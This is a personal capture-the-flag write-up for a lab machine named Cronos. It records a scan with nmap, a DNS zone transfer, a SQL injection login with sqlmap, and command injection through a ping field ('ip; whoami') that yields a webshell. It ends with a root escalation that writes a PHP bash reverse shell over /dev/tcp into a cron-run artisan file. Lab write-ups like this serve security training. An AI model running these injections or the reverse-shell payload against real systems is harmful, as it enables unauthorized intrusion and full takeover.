#### How many TCP Ports open
sudo nmap -sV target

![[Pasted image 20261031103757.png]]
#### What subdomain of `cronos.htb` is serving a login page over HTTP?
So port 80 had nothing for me but I see 53 so I will be using that
```
dig @10.129.227.211 -x 10.129.227.211
```
The `dig -x` command is used to perform a **reverse DNS lookup**, which translates an IP address into its corresponding domain name (Pointer or PTR record).

```
<<>> DiG 9.20.18-1~deb13u1-Debian <<>> @10.129.227.211 -x 10.129.227.211
; (1 server found)
;; global options: +cmd
;; Got answer:
;; ->>HEADER<<- opcode: QUERY, status: NOERROR, id: 28062
;; flags: qr aa rd ra; QUERY: 1, ANSWER: 1, AUTHORITY: 1, ADDITIONAL: 2

;; OPT PSEUDOSECTION:
; EDNS: version: 0, flags:; udp: 4096
;; QUESTION SECTION:
;211.227.129.10.in-addr.arpa.	IN	PTR

;; ANSWER SECTION:
211.227.129.10.in-addr.arpa. 604800 IN	PTR	ns1.cronos.htb.

;; AUTHORITY SECTION:
129.10.in-addr.arpa.	604800	IN	NS	ns1.cronos.htb.

;; ADDITIONAL SECTION:
ns1.cronos.htb.		604800	IN	A	10.10.10.13

;; Query time: 166 msec
;; SERVER: 10.129.227.211#53(10.129.227.211) (UDP)
;; WHEN: Sat Oct 31 13:35:46 EDT 2026
;; MSG SIZE  rcvd: 114

```
discovered the domain: **`cronos.htb`** and the DNS server hostname `ns1.cronos.htb`.

```
dig axfr cronos.htb @10.129.227.211
```
The command `dig axfr cronos.htb @10.129.227.211` attempts a **DNS Zone Transfer** for the domain `cronos.htb` against the nameserver at `10.129.227.211`.
![[Pasted image 20261031104333.png]]
So i discovered many subdomains which I will be now putting in etc/hosts

![[Pasted image 20261031104621.png]]

#### What is the heading at the top of the webpage once authenticated?
Hint was given that there is SQL injection so I ran sqlmap
```
sqlmap -u "http://admin.cronos.htb/" --data="username=abc&password=123" --cookie="PHPSESSID=obkaq29e60ahnr2sf82mnnnlh4" --batch

```
![[Pasted image 20261031105907.png]]
So I logged in and got my answer

#### Which user 
ping worked so i did ip; whoami

#### Flag
I have to put shell same way
and got flag now i have webshell access


#### CronTab Path
![[Pasted image 20261031112952.png]]
4th one

#### Does www-data have write permissions on the `artisan` binary?
Yes


#### Submit the flag located in the root user's home directory.
![[Pasted image 20261031113709.png]]
I cannot access it so imma leave it there

![[Pasted image 20261031120921.png]]
so php file is running as root on path /var/www/laravel/artisan
AND I AS A USER GOT ACCESS TO WRITE OR EDIT THAT FILE
so i will change its content to 

```
echo '<?php exec("bash -c \"bash -i >& /dev/tcp/10.10.15.191/5555 0>&1\""); ?>'
```
Another listener which  cron job will trigger, execute my code as root, and drop a root prompt into your terminal. 
